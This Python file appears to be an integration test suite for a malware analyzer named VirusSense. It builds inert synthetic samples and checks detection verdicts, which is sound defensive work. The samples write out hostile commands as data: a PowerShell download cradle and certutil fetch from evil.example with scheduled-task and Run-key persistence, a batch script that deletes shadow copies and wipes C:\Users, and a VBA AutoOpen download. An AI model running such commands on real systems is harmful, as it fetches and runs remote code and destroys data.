#!/usr/bin/env python3
"""VirusSense integration tests.

Builds synthetic, inert samples (crafted PE/ZIP/RAR5/CFB/PDF/RTF structures and
scripts), runs the analyzer on them and asserts verdicts and JSON fields.
Nothing here is real malware and nothing is ever executed.
"""
import base64
import io
import json
import os
import struct
import subprocess
import sys
import tempfile
import zipfile
import zlib

BIN = os.path.abspath(sys.argv[1])
WORK = tempfile.mkdtemp(prefix="virussense_it_")
FAIL = 0
TOTAL = 0


def check(cond, msg):
    global FAIL, TOTAL
    TOTAL += 1
    if not cond:
        FAIL += 1
        print("FAIL:", msg)


def write(name, data):
    p = os.path.join(WORK, name)
    with open(p, "wb") as f:
        f.write(data if isinstance(data, bytes) else data.encode())
    return p


def analyze(path, extra=()):
    jp = path + ".json"
    p = subprocess.run([BIN, path, "--json", jp, "--no-color", *extra],
                       capture_output=True, text=True, timeout=180)
    check(p.returncode in (0, 1, 2, 3), f"unexpected exit {p.returncode} for {path}: {p.stderr[:200]}")
    with open(jp, encoding="utf-8") as f:
        report = json.load(f)
    return p.returncode, report


def tags(report):
    return {t for e in report["evidence"] for t in e["tags"]}


def rule_ids(report):
    return {r["id"] for r in report["rules"]}


# ----------------------------- sample builders -----------------------------

def build_pe(imports, strings_blob=b"", upx=False):
    rdata_vaddr = 0x13000 if upx else 0x2000
    rdata_rawptr = 0x2200 if upx else 0x400

    def rva(off):
        return rdata_vaddr + off

    rd = bytearray()
    n = len(imports)
    rd += b"\0" * ((n + 1) * 20)
    dll_off, int_off, iat_off, hint_off = {}, {}, {}, {}
    for dll in imports:
        dll_off[dll] = len(rd)
        rd += dll.encode() + b"\0"
    for dll, funcs in imports.items():
        for fn in funcs:
            hint_off[(dll, fn)] = len(rd)
            rd += struct.pack("<H", 0) + fn.encode() + b"\0"
    for dll, funcs in imports.items():
        int_off[dll] = len(rd)
        for fn in funcs:
            rd += struct.pack("<I", rva(hint_off[(dll, fn)]))
        rd += b"\0" * 4
        iat_off[dll] = len(rd)
        for fn in funcs:
            rd += struct.pack("<I", rva(hint_off[(dll, fn)]))
        rd += b"\0" * 4
    for i, dll in enumerate(imports):
        struct.pack_into("<IIIII", rd, i * 20, rva(int_off[dll]), 0, 0,
                         rva(dll_off[dll]), rva(iat_off[dll]))
    rd += strings_blob
    while len(rd) % 0x200:
        rd += b"\0"

    if upx:
        sections = [
            (b"UPX0", 0x10000, 0x1000, 0, 0, 0xE0000020),
            (b"UPX1", 0x2000, 0x11000, 0x2000, 0x200, 0xE0000020),
            (b".idata", max(0x1000, len(rd)), rdata_vaddr, len(rd), rdata_rawptr, 0xC0000040),
        ]
        ep, timestamp, subsystem = 0x11000, 0, 2
        body = os.urandom(0x2000) + bytes(rd)
    else:
        sections = [
            (b".text", 0x1000, 0x1000, 0x200, 0x200, 0x60000020),
            (b".rdata", max(0x1000, len(rd)), rdata_vaddr, len(rd), rdata_rawptr, 0x40000040),
        ]
        ep, timestamp, subsystem = 0x1000, 0x65000000, 3
        body = b"\xCC" * 0x200 + bytes(rd)

    nsec = len(sections)
    hdr = bytearray(0x200)
    hdr[0:2] = b"MZ"
    struct.pack_into("<I", hdr, 0x3C, 0x80)
    hdr[0x80:0x84] = b"PE\0\0"
    struct.pack_into("<HHIIIHH", hdr, 0x84, 0x14C, nsec, timestamp, 0, 0, 0xE0, 0x102)
    opt = 0x98
    struct.pack_into("<H", hdr, opt, 0x10B)
    struct.pack_into("<I", hdr, opt + 16, ep)
    struct.pack_into("<I", hdr, opt + 28, 0x400000)
    last = sections[-1]
    size_image = ((last[2] + last[1] + 0xFFF) // 0x1000) * 0x1000
    struct.pack_into("<I", hdr, opt + 56, size_image)
    struct.pack_into("<I", hdr, opt + 60, 0x200)
    struct.pack_into("<H", hdr, opt + 68, subsystem)
    struct.pack_into("<H", hdr, opt + 70, 0x140)
    struct.pack_into("<I", hdr, opt + 92, 16)
    struct.pack_into("<II", hdr, opt + 96 + 8, rdata_vaddr, (n + 1) * 20)
    for i, (name, vs, va, rs, rp, ch) in enumerate(sections):
        o = 0x178 + i * 40
        hdr[o:o + 8] = name.ljust(8, b"\0")
        struct.pack_into("<IIII", hdr, o + 8, vs, va, rs, rp)
        struct.pack_into("<I", hdr, o + 36, ch)
    return bytes(hdr) + body


def ovba_compress(data):
    out = bytearray(b"\x01")
    i = 0
    while i < len(data):
        chunk = bytearray(b"\x00")
        for _ in range(8):
            if i < len(data):
                chunk.append(data[i])
                i += 1
        header = 0x8000 | (len(chunk) + 2 - 3)
        out += struct.pack("<H", header) + chunk
    return bytes(out)


def build_macro_doc(module_offset=0):
    def rec(rid, data):
        return struct.pack("<HI", rid, len(data)) + data

    dir_stream = b"".join([
        rec(0x0001, struct.pack("<I", 1)),
        rec(0x0004, b"Project"),
        rec(0x0005, b""),
        struct.pack("<HI", 0x0009, 4) + struct.pack("<IH", 0x01000000, 1),
        rec(0x000C, b"X" * 5000),
        rec(0x000F, struct.pack("<H", 1)),
        rec(0x0013, struct.pack("<H", 0xFFFF)),
        rec(0x0019, b"Module1"),
        rec(0x001A, b"Module1"),
        rec(0x0032, "Module1".encode("utf-16-le")),
        rec(0x001C, b""),
        rec(0x0031, struct.pack("<I", module_offset)),
        rec(0x001E, struct.pack("<I", 0)),
        rec(0x002C, struct.pack("<H", 0xFFFF)),
        rec(0x0021, b""),
        rec(0x002B, b""),
    ])
    src = ('Attribute VB_Name = "Module1"\r\n'
           'Sub AutoOpen()\r\n'
           'Shell "powershell -nop -w hidden -enc SQBFAFgA", vbHide\r\n'
           'URLDownloadToFile 0, "http://evil.example/x.exe", "C:\\Users\\Public\\x.exe", 0, 0\r\n'
           'End Sub\r\n')
    src += "' padding " + "A" * 4200 + "\r\n"
    dir_c = ovba_compress(dir_stream)
    mod_c = ovba_compress(b"X" * module_offset + src.encode())
    vba_proj = b"\xCC\x61\xFF\xFF" + b"\0" * 4200
    streams = [("dir", dir_c), ("Module1", mod_c), ("_VBA_PROJECT", vba_proj)]

    SEC = 512
    fat = [0xFFFFFFFD, 2, 0xFFFFFFFE]  # sid0 FAT sector, dir chain 1->2->END
    starts, blobs = {}, []
    next_sid = 3
    for name, data in streams:
        starts[name] = next_sid
        nsec = (len(data) + SEC - 1) // SEC
        for k in range(nsec):
            fat.append(next_sid + k + 1 if k + 1 < nsec else 0xFFFFFFFE)
        blobs.append(data + b"\0" * (nsec * SEC - len(data)))
        next_sid += nsec
    while len(fat) % 128:
        fat.append(0xFFFFFFFF)
    fat_sector = struct.pack("<%dI" % len(fat), *fat)

    def entry(name, typ, child, left, right, start, size):
        nb = name.encode("utf-16-le") + b"\0\0"
        e = bytearray(128)
        e[0:len(nb)] = nb
        struct.pack_into("<H", e, 0x40, len(nb))
        e[0x42] = typ
        struct.pack_into("<III", e, 0x44, left, right, child)
        struct.pack_into("<I", e, 0x74, start)
        struct.pack_into("<Q", e, 0x78, size)
        return bytes(e)

    NS = 0xFFFFFFFF
    dirents = [
        entry("Root Entry", 5, 1, NS, NS, 0xFFFFFFFE, 0),
        entry("Macros", 1, 2, NS, NS, 0, 0),
        entry("VBA", 1, 3, NS, NS, 0, 0),
        entry("dir", 2, NS, NS, 4, starts["dir"], len(dir_c)),
        entry("Module1", 2, NS, NS, 5, starts["Module1"], len(mod_c)),
        entry("_VBA_PROJECT", 2, NS, NS, NS, starts["_VBA_PROJECT"], len(vba_proj)),
    ]
    dirdata = b"".join(dirents)
    dirdata += b"\0" * (1024 - len(dirdata))

    header = bytearray(512)
    header[0:8] = b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1"
    struct.pack_into("<H", header, 0x18, 0x3E)
    struct.pack_into("<H", header, 0x1A, 3)
    struct.pack_into("<H", header, 0x1C, 0xFFFE)
    struct.pack_into("<HH", header, 0x1E, 9, 6)
    struct.pack_into("<I", header, 0x2C, 1)
    struct.pack_into("<I", header, 0x30, 1)
    struct.pack_into("<I", header, 0x38, 4096)
    struct.pack_into("<I", header, 0x3C, 0xFFFFFFFE)
    struct.pack_into("<I", header, 0x40, 0)
    struct.pack_into("<I", header, 0x44, 0xFFFFFFFE)
    struct.pack_into("<I", header, 0x48, 0)
    struct.pack_into("<I", header, 0x4C, 0)
    for i in range(1, 109):
        struct.pack_into("<I", header, 0x4C + i * 4, 0xFFFFFFFF)
    return bytes(header) + fat_sector + dirdata + b"".join(blobs)


def build_rar5():
    out = bytearray(b"Rar!\x1A\x07\x01\x00")

    def vint(v):
        b = bytearray()
        while True:
            x = v & 0x7F
            v >>= 7
            if v:
                x |= 0x80
            b.append(x)
            if not v:
                return bytes(b)

    def header(body):
        return b"\0\0\0\0" + vint(len(body)) + body

    out += header(vint(4) + vint(0) + vint(0))  # main archive header
    name = b"setup.exe"
    body = (vint(2) + vint(0x0001) + vint(2) +  # type file, extra present, extra size 2
            vint(0) + vint(1000) + vint(0) + vint(0) + vint(0) +
            vint(len(name)) + name +
            bytes([2, 1]))  # extra record: encryption
    out += header(body)
    return bytes(out)


def build_pdf():
    js = b'app.launchURL("http://evil.example/x");'
    payload = b'var a = unescape("%u9090%u9090"); eval(a); app.launchURL("http://compressed-only.evil.example/y");'
    compressed = zlib.compress(payload)
    return (b"%PDF-1.7\n"
            b"1 0 obj\n<< /Type /Catalog /OpenAction 2 0 R /Names << /JavaScript 3 0 R >> >>\nendobj\n"
            b"2 0 obj\n<< /S /JavaScript /JS (" + js + b") >>\nendobj\n"
            b"3 0 obj\n<< /Length " + str(len(compressed)).encode() +
            b" /Filter /FlateDecode >>\nstream\n" + compressed + b"\nendstream\nendobj\n"
            b"4 0 obj\n<< /Type /Filespec /EF << /F 5 0 R >> /F (payload.exe) >>\nendobj\n"
            b"5 0 obj\n<< /Type /EmbeddedFile >>\nstream\nMZ\x90\x00\nendstream\nendobj\n"
            b"6 0 obj\n<< /S /Launch /F (cmd.exe) >>\nendobj\n"
            b"trailer\n<< /Root 1 0 R >>\n%%EOF\n")


def utf16_b64(s):
    return base64.b64encode(s.encode("utf-16-le")).decode()


# --------------------------------- tests ---------------------------------

def main():
    # benign
    p = write("benign.txt", "Hello world\nThis is a perfectly benign document.\n")
    rc, rep = analyze(p)
    check(rc == 0, "benign rc")
    check(rep["verdict"]["score"] <= 20, "benign score")

    # empty
    p = write("empty.bin", b"")
    rc, rep = analyze(p)
    check(rc == 0 and rep["file"]["type"] == "empty", "empty file")

    # obfuscated PowerShell downloader
    cradle = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/stage2.ps1')"
    blob = utf16_b64(cradle)
    ps = (
        "$ErrorActionPreference = 'SilentlyContinue'\r\n"
        "$b = '" + blob + "'\r\n"
        "$s = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b))\r\n"
        "Invoke-Expression $s\r\n"
        "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -nop -enc " + blob + "\r\n"
        "certutil -urlcache -split -f http://evil.example/p.exe \"$env:TEMP\\p.exe\"\r\n"
        "schtasks /create /tn Updater /tr \"$env:APPDATA\\p.exe\" /sc onlogon /f\r\n"
        "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /d \"$env:APPDATA\\p.exe\" /f\r\n"
    )
    p = write("downloader.ps1", ps)
    rc, rep = analyze(p)
    check(rc >= 2, "downloader rc>=2")
    check(rep["script"]["decoded_layers"] >= 1, "downloader decoded layer")
    check("script_downloader" in rule_ids(rep), "downloader rule")
    check("persistence" in rule_ids(rep), "persistence rule")

    # ransomware batch
    bat = (
        "@echo off\r\n"
        "vssadmin delete shadows /all /quiet\r\n"
        "wbadmin delete catalog -quiet\r\n"
        "bcdedit /set {default} recoveryenabled No\r\n"
        "bcdedit /set {default} bootstatuspolicy ignoreallfailures\r\n"
        "del /f /s /q C:\\Users\\*.*\r\n"
        "net stop \"SQL Server\"\r\n"
        "taskkill /f /im excel.exe\r\n"
    )
    p = write("ransom.bat", bat)
    rc, rep = analyze(p)
    check(rc == 3, "ransom rc==3")
    check("ransomware_script" in rule_ids(rep), "ransomware rule")
    check("wiper" in rule_ids(rep), "wiper rule")

    # trojan PE
    imports = {
        "KERNEL32.dll": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread",
                          "LoadLibraryA", "GetProcAddress", "DeleteFileA",
                          "GetLogicalDriveStringsA", "FindFirstFileA"],
        "urlmon.dll": ["URLDownloadToFileA"],
        "WINHTTP.dll": ["WinHttpSendRequest", "WinHttpOpen"],
        "USER32.dll": ["SetWindowsHookExA", "GetAsyncKeyState"],
        "ADVAPI32.dll": ["CryptEncrypt", "RegSetValueExA"],
        "SHELL32.dll": ["ShellExecuteA"],
    }
    blob = (b"http://evil.example/payload.exe\x00"
            b"Software\\Microsoft\\Windows\\CurrentVersion\\Run\x00"
            b"Login Data\x00wallet.dat\x00%TEMP%\\svc.exe\x00"
            b"stratum+tcp://pool.evil.example:3333\x00")
    trojan = build_pe(imports, blob)
    p = write("trojan.exe", trojan)
    rc, rep = analyze(p)
    check(rc == 3, "trojan rc==3")
    check(rep["pe"]["valid"], "trojan pe valid")
    check(len(rep["pe"]["imphash"]) == 32, "trojan imphash")
    check(sum(len(i["functions"]) for i in rep["pe"]["imports"]) == 16, "trojan import count")
    rt = rule_ids(rep)
    check("rat_injection" in rt, "trojan RAT rule")
    check("keylogger" in rt, "trojan keylogger rule")
    check("ransomware_crypto" in rt, "trojan ransomware rule")
    check("stealer_combo" in rt, "trojan stealer rule")
    check("miner" in rt, "trojan miner rule")

    # packed PE
    packed = build_pe({"KERNEL32.dll": ["LoadLibraryA", "GetProcAddress"]}, upx=True)
    p = write("packed.exe", packed)
    rc, rep = analyze(p)
    check(rc >= 1, "packed rc>=1")
    pt = tags(rep)
    check("pack:upx" in pt, "packed UPX name")
    check("pack:high_entropy" in pt, "packed entropy")
    check("pack:dynamic_api" in pt, "packed dynamic api")

    # masquerading PE
    p = write("invoice.pdf.exe", trojan)
    rc, rep = analyze(p)
    check(rc == 3, "masq rc")
    mt = tags(rep)
    check("meta:mismatch" in mt, "masq mismatch")
    check("meta:double_ext" in mt, "masq double ext")

    # weaponized ZIP
    inner_buf = io.BytesIO()
    with zipfile.ZipFile(inner_buf, "w") as iz:
        iz.writestr("readme.txt", "inner")
    zpath = os.path.join(WORK, "evil.zip")
    with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("invoice.pdf.exe", b"MZ\x90\x00stub")
        zf.writestr("../../evil.bat", bat)
        zf.writestr("inner.zip", inner_buf.getvalue())
        zf.writestr("bomb.bin", b"A" * (20 * 1024 * 1024))
    rc, rep = analyze(zpath)
    check(rc >= 1, "zip rc>=1")
    zt = tags(rep)
    check("arch:traversal" in zt, "zip traversal")
    check("arch:double_ext" in zt, "zip double ext")
    check("arch:bomb" in zt, "zip bomb ratio")
    check("arch:nested" in zt, "zip nested")
    check("archive_payload" in rule_ids(rep), "zip rule")
    check(rep["archive"]["listing_complete"], "zip listing complete")

    # macro DOC (CFB + MS-OVBA)
    p = write("macro.doc", build_macro_doc())
    rc, rep = analyze(p)
    check(rc >= 2, "macro doc rc>=2")
    check(rep["doc"] is not None, "macro doc section")
    check("Module1" in rep["doc"]["macro_modules"], "macro module extracted")
    check(any("autoopen" in a for a in rep["doc"]["auto_exec"]), "macro autoexec")
    check("macro_autoexec" in rule_ids(rep), "macro rule")
    check("doc:macro" in tags(rep), "macro presence")

    # A nonzero MODULEOFFSET is relative to decompressed source, not compressed input.
    p = write("macro_offset.doc", build_macro_doc(module_offset=37))
    rc, rep = analyze(p)
    check(rc >= 2, "macro offset doc rc>=2")
    check(rep["doc"] is not None and "Module1" in rep["doc"]["macro_modules"],
          "macro offset module extracted")
    check(any("autoopen" in a for a in rep["doc"]["auto_exec"]), "macro offset autoexec")
    check(any(ioc["value"] == "http://evil.example/x.exe" for ioc in rep["iocs"]),
          "macro offset source scanned")

    # PDF with automatic JS
    p = write("evil.pdf", build_pdf())
    rc, rep = analyze(p)
    check(rc >= 1, "pdf rc>=1")
    pdf_t = tags(rep)
    check("pdf:openaction" in pdf_t, "pdf openaction")
    check("pdf:js" in pdf_t, "pdf js")
    check("pdf:js_exploit" in pdf_t, "pdf js exploit")
    check("pdf:embedded" in pdf_t, "pdf embedded")
    check("pdf_autojs" in rule_ids(rep), "pdf rule")
    if any("without zlib" in item for item in rep["limitations"]):
        check("PDF compressed streams not inspected" in rep["limitations"],
              "pdf zlib limitation reported")
    else:
        check(any("compressed-only.evil.example" in ioc["value"] for ioc in rep["iocs"]),
              "pdf flate stream inflated")

    # RTF exploit surface
    rtf = (b"{\\rtf1\\ansi\\deff0 {\\fonttbl {\\f0 Arial;}}\n"
           b"\\object\\objemb\\objupdate {\\*\\objclass Equation.3}\n"
           b"{\\objdata 0102030405 " + b"4d5a9000" * 40 + b"90909090}\n}")
    p = write("evil.rtf", rtf)
    rc, rep = analyze(p)
    check(rc >= 1, "rtf rc>=1")
    rtf_t = tags(rep)
    check("rtf:objupdate" in rtf_t, "rtf objupdate")
    check("doc:equation" in rtf_t, "rtf equation")
    check("rtf:embedded_pe" in rtf_t, "rtf embedded pe")

    # RAR5 with encrypted entry
    p = write("sample.rar", build_rar5())
    rc, rep = analyze(p)
    check(rc >= 1, "rar rc>=1")
    check(rep["archive"]["format"] == "rar5", "rar5 format")
    check(rep["archive"]["encrypted"], "rar5 encrypted")
    check(rep["archive"]["entries"][0]["name"] == "setup.exe", "rar5 entry name")

    # 7z probe (no libarchive in this build)
    seven = (b"7z\xBC\xAF\x27\x1C\x00\x04" + struct.pack("<I", 0) +
             struct.pack("<Q", 0) + struct.pack("<Q", 1) + struct.pack("<I", 0) + b"\x17")
    p = write("sample.7z", seven)
    rc, rep = analyze(p)
    check(rep["file"]["type"] == "7z", "7z type")
    check(rep["archive"]["format"] == "7z", "7z archive format")

    # size limit (sparse file, rejected before reading)
    big = os.path.join(WORK, "huge.bin")
    with open(big, "wb") as f:
        f.truncate(501 * 1024 * 1024)
    p = subprocess.run([BIN, big, "--no-color"], capture_output=True, text=True, timeout=60)
    check(p.returncode == 11, "500MB limit enforced")

    # CLI modes
    p = write("benign2.txt", "just text\n")
    q = subprocess.run([BIN, p, "--quiet", "--no-color"], capture_output=True, text=True, timeout=60)
    check(q.stdout.startswith("score="), "quiet mode")
    mdp = os.path.join(WORK, "report.md")
    subprocess.run([BIN, p, "--md", mdp, "--no-color"], capture_output=True, timeout=60)
    with open(mdp, encoding="utf-8") as f:
        md = f.read()
    check("# VirusSense report" in md, "markdown report")
    check("## Understanding mode" in md, "markdown understanding mode")
    j = subprocess.run([BIN, p, "--json", "-", "--quiet", "--no-color"],
                       capture_output=True, text=True, timeout=60)
    check(j.returncode in (0, 1, 2, 3), f"json stdout exit {j.returncode}")
    report = None
    try:
        report = json.loads(j.stdout)
        check(isinstance(report, dict) and "tool" in report and "verdict" in report,
              "json stdout schema")
    except (json.JSONDecodeError, TypeError) as exc:
        check(False, f"json stdout is not valid JSON: {exc}")
    check(isinstance(report, dict) and isinstance(report.get("understanding"), dict) and
          "plain_verdict" in report["understanding"] and
          "rule_coverage" in report["understanding"] and
          "score_explanations" in report["understanding"],
          "JSON understanding mode schema")
    explain = subprocess.run([BIN, p, "--explain", "--no-color"],
                             capture_output=True, text=True, timeout=60)
    check(explain.returncode in (0, 1, 2, 3), "explain CLI accepted")
    check("Understanding Mode" in explain.stdout and "Confidence:" in explain.stdout and
          "Do not execute" in explain.stdout, "explain CLI plain-language content")
    explain_collision = subprocess.run([BIN, p, "--explain", "--json", "-", "--no-color"],
                                       capture_output=True, text=True, timeout=60)
    check(explain_collision.returncode == 4, "explain/stdout collision rejected")

    rules_path = os.path.join(WORK, "custom-rules.json")
    with open(rules_path, "w", encoding="utf-8") as f:
        json.dump({"rules": [{"id": "custom:test", "family": "Custom test",
                              "description": "custom integration rule", "weight": 1,
                              "severity": "low", "any_of": [["api:remote_thread"]],
                              "min_evidence": 1}]}, f)
    with open(rules_path, "rb") as f:
        original_rules = f.read()
    for output_option in ("--json", "--md", "--html"):
        collision = subprocess.run(
            [BIN, os.path.join(WORK, "trojan.exe"), "--rules", rules_path,
             output_option, rules_path, "--quiet", "--no-color"],
            capture_output=True, text=True, timeout=60)
        check(collision.returncode == 10, f"rules/{output_option} collision rejected")
        with open(rules_path, "rb") as f:
            check(f.read() == original_rules, f"rules preserved after {output_option} collision")
    rules_input_collision = subprocess.run(
        [BIN, rules_path, "--rules", rules_path, "--json", "-", "--quiet", "--no-color"],
        capture_output=True, text=True, timeout=60)
    check(rules_input_collision.returncode == 10, "rules/input collision rejected")
    with open(rules_path, "rb") as f:
        check(f.read() == original_rules, "rules preserved after input collision")

    rules_run = subprocess.run([BIN, os.path.join(WORK, "trojan.exe"), "--rules", rules_path,
                                "--json", "-", "--quiet", "--no-color"],
                               capture_output=True, text=True, timeout=60)
    check(rules_run.returncode in (0, 1, 2, 3), "custom rules CLI accepted")
    try:
        custom_report = json.loads(rules_run.stdout)
        check("custom:test" in rule_ids(custom_report), "custom rule evaluated")
        check("behavior_map" in custom_report, "behavior map serialized")
        check("understanding" in custom_report, "custom rules include understanding mode")
        coverage = custom_report["understanding"].get("rule_coverage", [])
        check(any(item.get("id") == "custom:test" and item.get("matched")
                  for item in coverage), "custom rule dry-run coverage serialized")
    except (json.JSONDecodeError, TypeError) as exc:
        check(False, f"custom rules JSON is invalid: {exc}")

    html_path = os.path.join(WORK, "report.html")
    html_run = subprocess.run([BIN, p, "--html", html_path, "--quiet", "--no-color"],
                              capture_output=True, text=True, timeout=60)
    check(html_run.returncode == 0, "HTML report CLI succeeded")
    with open(html_path, encoding="utf-8") as f:
        html = f.read()
    check("<html" in html and "VirusSense" in html, "self-contained HTML report")
    check("id=\"understanding\"" in html, "HTML understanding mode")
    check("src=\"http" not in html and "href=\"http" not in html,
          "HTML report has no external resources")

    q = subprocess.run([BIN, p, "--scan-limit", "-1", "--no-color"],
                       capture_output=True, text=True, timeout=60)
    check(q.returncode == 4, "negative numeric argument rejected")
    with open(p, "rb") as f:
        original = f.read()
    q = subprocess.run([BIN, p, "--json", p, "--no-color"],
                       capture_output=True, text=True, timeout=60)
    check(q.returncode == 10, "input/report path collision rejected")
    with open(p, "rb") as f:
        check(f.read() == original, "input preserved after report collision")
    if os.name == "nt":
        alias_json = os.path.join(WORK, "alias-report.json")
        alias_md = os.path.join(WORK, "ALIAS-REPORT.JSON")
        for alias in (alias_json, alias_md):
            if os.path.exists(alias):
                os.remove(alias)
        q = subprocess.run([BIN, p, "--json", alias_json, "--md", alias_md,
                            "--quiet", "--no-color"], capture_output=True, text=True, timeout=60)
        check(q.returncode == 10, "case-variant report/report alias rejected")
        check(not os.path.exists(alias_json) and not os.path.exists(alias_md),
              "case-variant report alias creates no output")
        unicode_json = os.path.join(WORK, "alias-\u00c4.json")
        unicode_md = os.path.join(WORK, "alias-\u00e4.json")
        for alias in (unicode_json, unicode_md):
            if os.path.exists(alias):
                os.remove(alias)
        q = subprocess.run([BIN, p, "--json", unicode_json, "--md", unicode_md,
                            "--quiet", "--no-color"], capture_output=True, text=True, timeout=60)
        check(q.returncode == 10, "Unicode case-variant report alias rejected")
        check(not os.path.exists(unicode_json) and not os.path.exists(unicode_md),
              "Unicode case-variant report alias creates no output")
    q = subprocess.run([BIN, p, "--json", os.path.join(WORK, "missing", "report.json"),
                        "--no-color"], capture_output=True, text=True, timeout=60)
    check(q.returncode == 10, "report write failure returned")

    print(f"\nintegration: {TOTAL} checks, {FAIL} failures (samples in {WORK})")
    return 1 if FAIL else 0


if __name__ == "__main__":
    sys.exit(main())
